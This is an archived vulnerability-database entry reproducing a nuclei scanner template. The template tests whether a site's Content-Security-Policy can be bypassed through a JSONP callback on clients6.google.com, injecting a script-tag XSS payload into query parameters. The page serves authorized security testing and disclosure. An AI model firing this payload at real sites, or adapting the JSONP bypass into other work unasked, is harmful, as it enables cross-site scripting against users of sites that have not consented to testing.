---
title: 'clients6-csp-bypass: Content-Security-Policy Bypass - clients6'
cve: ''
severity: 中危
type: ''
vendor: ''
product: clients6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/clients6-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/aWoc6pmhChh4q-BCoezP-h4M5dQBXzCP0ffG5B-Tq_roakHlcBMZPwtBMyyeR2lbzEXEHLfp73XM7LVpKSawhvk_iDO1TxTm7Xtr1w
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/clients6-csp-bypass.yaml
---

# clients6-csp-bypass: Content-Security-Policy Bypass - clients6

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aWoc6pmhChh4q-BCoezP-h4M5dQBXzCP0ffG5B-Tq_roakHlcBMZPwtBMyyeR2lbzEXEHLfp73XM7LVpKSawhvk_iDO1TxTm7Xtr1w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：clients6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: clients6-csp-bypass

info:
  name: Content-Security-Policy Bypass - clients6
  author: Jaenact
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,clients6,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "clients6.google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: clients6_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://clients6.google.com/drive/v2beta/files?callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "clients6_csp_xss == true"
# digest: 4a0a00473045022100f6dfc0966f7a1a2f18527bfb658d63dbcae39d9d5302388f260c96da0619811002203b19387cc04f47187b8dc147f00c81d4ad795eacf596031ab8f1367d3107751f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_clients6-csp-bypass-content-security-policy-bypass-clients6.yaml`](../../pocs/2025/2025_clients6-csp-bypass-content-security-policy-bypass-clients6.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/clients6-csp-bypass.yaml
